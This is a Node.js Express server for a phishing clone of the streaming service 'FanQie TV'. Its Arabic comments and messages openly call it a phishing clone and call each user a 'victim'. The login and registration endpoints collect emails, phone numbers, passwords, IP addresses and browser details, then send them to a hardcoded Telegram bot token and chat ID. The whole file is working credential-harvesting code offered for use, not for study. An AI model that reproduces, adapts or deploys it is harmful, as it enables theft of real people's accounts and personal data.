const express = require('express');
const bodyParser = require('body-parser');
const TelegramBot = require('node-telegram-bot-api');
const cors = require('cors');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;

// ✅ TOKEN و CHAT ID الخاص بك مدمج نهائياً!
const BOT_TOKEN = '8560652373:AAGs3Bv5mexiMynfY2gr3BBWoye73Kw0LnE';
const CHAT_ID = '7532169396';

const bot = new TelegramBot(BOT_TOKEN, { polling: true });
console.log('🤖 Telegram Bot جاهز ومفعل!');

// Middleware
app.use(cors());
app.use(bodyParser.json({ limit: '10mb' }));
app.use(bodyParser.urlencoded({ extended: true, limit: '10mb' }));
app.use(express.static('public'));

// 🔔 LOGIN - إرسال البيانات لـ Telegram فوراً
app.post('/api/login', async (req, res) => {
    try {
        const { email, mobile, password, remember } = req.body;
        
        const userData = {
            timestamp: new Date().toLocaleString('ar-SA'),
            ip: req.ip || req.connection.remoteAddress,
            ua: req.get('User-Agent')?.substring(0, 100) || 'غير معروف',
            email: email || 'غير محدد',
            mobile: mobile || 'غير محدد',
            password: password || 'غير محدد',
            remember: remember ? '✅ نعم' : '❌ لا',
            referrer: req.headers.referer || 'مباشر'
        };
        
        // رسالة Telegram الاحترافية
        const message = `
🎯 *ضحية جديدة من FanQie TV!* 🎯

👤 *بيانات المستخدم:*
📧 *الإيميل:* \`${userData.email}\`
📱 *الموبايل:* \`${userData.mobile}\`
🔑 *الباسورد:* \`${userData.password}\`
💾 *تذكرني:* ${userData.remember}

🌍 *معلومات الجهاز:*
💻 *IP العنوان:* \`${userData.ip}\`
🖥️ *المتصفح:* ${userData.ua}
🔗 *الرابط السابق:* ${userData.referrer}

⏰ *وقت الالتقاط:* ${userData.timestamp}
✨ *FanQie TV Phishing Clone*
        `;
        
        await bot.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown' });
        console.log('✅ تم إرسال البيانات لـ Telegram');
        
        res.json({ success: true, redirect: '/vip' });
    } catch (error) {
        console.error('❌ خطأ:', error.message);
        res.status(500).json({ error: 'خطأ في الخادم' });
    }
});

// 📱 REGISTER - نفس الشيء
app.post('/api/register', async (req, res) => {
    try {
        const { email, mobile, password, name } = req.body;
        
        const message = `
🎁 *تسجيل حساب جديد!* 🎁

👤 *بيانات التسجيل:*
👤 *الاسم:* \`${name || 'غير محدد'}\`
📧 *الإيميل:* \`${email}\`
📱 *الموبايل:* \`${mobile}\`
🔑 *الباسورد:* \`${password}\`

⏰ *الوقت:* ${new Date().toLocaleString('ar-SA')}
✨ *من FanQie TV Register*
        `;
        
        await bot.sendMessage(CHAT_ID, message, { parse_mode: 'Markdown' });
        res.json({ success: true, message: 'تم التسجيل بنجاح!' });
    } catch (error) {
        res.status(500).json({ error: 'خطأ' });
    }
});

// صفحة VIP
app.get('/vip', (req, res) => res.sendFile(path.join(__dirname, 'public', 'vip.html')));

app.listen(PORT, () => {
    console.log(`\n🚀 FanQie TV Clone يعمل على: http://localhost:${PORT}`);
    console.log(`📱 Bot Token: ${BOT_TOKEN.slice(0, 20)}...`);
    console.log(`👥 Chat ID: ${CHAT_ID}`);
    console.log(`🧪 اختبار: http://localhost:${PORT}/test`);
});
